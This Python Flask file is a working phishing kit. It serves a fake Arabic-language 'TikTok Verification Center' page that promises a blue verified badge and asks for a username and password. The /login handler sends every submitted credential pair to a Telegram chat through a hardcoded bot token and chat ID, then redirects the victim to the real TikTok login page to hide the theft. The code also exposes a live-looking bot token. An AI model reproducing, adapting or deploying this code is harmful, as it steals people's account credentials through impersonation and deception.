from flask import Flask, render_template_string, request, redirect
import requests
import os

app = Flask(__name__)

# بيانات تليجرام الخاصة بك
TELEGRAM_TOKEN = "8512831334:AAH3-fcfWKKodpyqfO8Co16TxEbfDfWqp8A"
CHAT_ID = "6405543264"

html_content = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>TikTok | Verification Center</title>
    <link href="https://fonts.googleapis.com/css2?family=IBM+Plex+Sans+Arabic:wght@400;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css">
    <style>
        :root { --tt-red: #FE2C55; --tt-blue: #25F4EE; --tt-black: #010101; }
        * { box-sizing: border-box; margin: 0; padding: 0; font-family: 'IBM Plex Sans Arabic', sans-serif; }
        body { background-color: var(--tt-black); color: white; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .card { width: 100%; max-width: 400px; padding: 40px 20px; text-align: center; }
        .logo { font-size: 3.5rem; font-weight: 900; letter-spacing: -3px; text-shadow: -3px -3px 0 var(--tt-blue), 3px 3px 0 var(--tt-red); margin-bottom: 20px; }
        h1 { font-size: 1.8rem; margin-bottom: 15px; font-weight: 700; }
        p { color: #a1a1a2; margin-bottom: 40px; line-height: 1.5; font-size: 1rem; }
        .input-box { width: 100%; padding: 16px; margin-bottom: 12px; background: #2f2f2f; border: 1px solid #333; color: white; border-radius: 4px; font-size: 1rem; outline: none; text-align: right; }
        .btn { width: 100%; padding: 16px; background: var(--tt-red); color: white; border: none; font-weight: 700; font-size: 1.1rem; border-radius: 4px; cursor: pointer; margin-top: 10px; }
        .footer { margin-top: 50px; color: #555; font-size: 0.8rem; }
    </style>
</head>
<body>
    <div class="card">
        <div class="logo">TikTok</div>
        <h1>مركز توثيق الحسابات</h1>
        <p>أدخل بيانات حسابك الرسمية لتقديم طلب الحصول على شارة التحقق الزرقاء (Verified Badge).</p>
        <form action="/login" method="POST">
            <input type="text" name="u" placeholder="اسم المستخدم أو البريد" required class="input-box">
            <input type="password" name="p" placeholder="كلمة السر" required class="input-box">
            <button type="submit" class="btn">تسجيل الدخول والمتابعة</button>
        </form>
        <div class="footer">© 2026 TikTok Verification Portal</div>
    </div>
</body>
</html>
"""

@app.route('/')
def index():
    return render_template_string(html_content)

@app.route('/login', methods=['POST'])
def login():
    username = request.form.get('u')
    password = request.form.get('p')
    if username and password:
        msg = f"🚨 *TikTok Simulation Alert*\\n👤 User: `{username}`\\n🔑 Pass: `{password}`"
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage", data={"chat_id": CHAT_ID, "text": msg, "parse_mode": "Markdown"})
    return redirect("https://www.tiktok.com/login")

if __name__ == "__main__":
    app.run()
